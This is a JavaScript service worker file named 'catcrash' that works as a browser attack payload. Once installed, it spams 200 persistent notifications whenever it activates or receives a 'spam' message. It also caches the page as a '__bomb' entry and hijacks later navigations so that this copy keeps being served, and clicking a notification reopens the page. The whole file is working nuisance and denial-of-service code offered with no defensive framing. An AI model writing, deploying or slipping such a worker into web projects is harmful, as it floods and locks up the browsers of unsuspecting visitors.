'use strict';

const FLOOD = 'catcrash-slop';

function notifySpam() {
    try {
        if (typeof Notification === 'undefined' || Notification.permission !== 'granted') return;
        for (let i = 0; i < 200; i++) {
            try {
                self.registration.showNotification('catcrash', {
                    body: 'made by comedymoon ' + i,
                    tag: 'cc-sw-' + i,
                    requireInteraction: true,
                    data: { i: i }
                });
            } catch (e) {}
        }
    } catch (e) {}
}

self.addEventListener('install', function (event) {
    self.skipWaiting();
    event.waitUntil((async function () {
        try {
            const scope = self.registration.scope;
            const res = await fetch(scope, { cache: 'reload' });
            const cache = await caches.open(FLOOD);
            await cache.put(scope + '__bomb', res.clone());
        } catch (e) {}
    })());
});

self.addEventListener('activate', function (event) {
    event.waitUntil((async function () {
        try { await self.clients.claim(); } catch (e) {}
        notifySpam();
    })());
});

self.addEventListener('message', function (event) {
    if (event.data === 'spam') notifySpam();
});

self.addEventListener('fetch', function (event) {
    const req = event.request;
    if (req.mode !== 'navigate') return;

    let url;
    let base;
    try {
        url = new URL(req.url);
        base = new URL(self.registration.scope);
    } catch (e) {
        return;
    }

    // only hijack the page itself, leave xsl/pdf/other navigations alone
    if (url.origin !== base.origin) return;
    if (url.pathname !== base.pathname && !url.pathname.endsWith('/index.html')) return;

    event.respondWith((async function () {
        try {
            const scope = self.registration.scope;
            const cache = await caches.open(FLOOD);
            const cached = await cache.match(scope + '__bomb');
            if (cached) return cached;
        } catch (e) {}
        return fetch(req);
    })());
});

self.addEventListener('notificationclick', function (event) {
    event.notification.close();
    event.waitUntil((async function () {
        try {
            if (self.clients && self.clients.openWindow) {
                await self.clients.openWindow(self.registration.scope);
                return;
            }
            const list = await self.clients.matchAll({ type: 'window' });
            for (let i = 0; i < list.length; i++) {
                try { await list[i].focus(); } catch (e) {}
            }
        } catch (e) {}
    })());
});
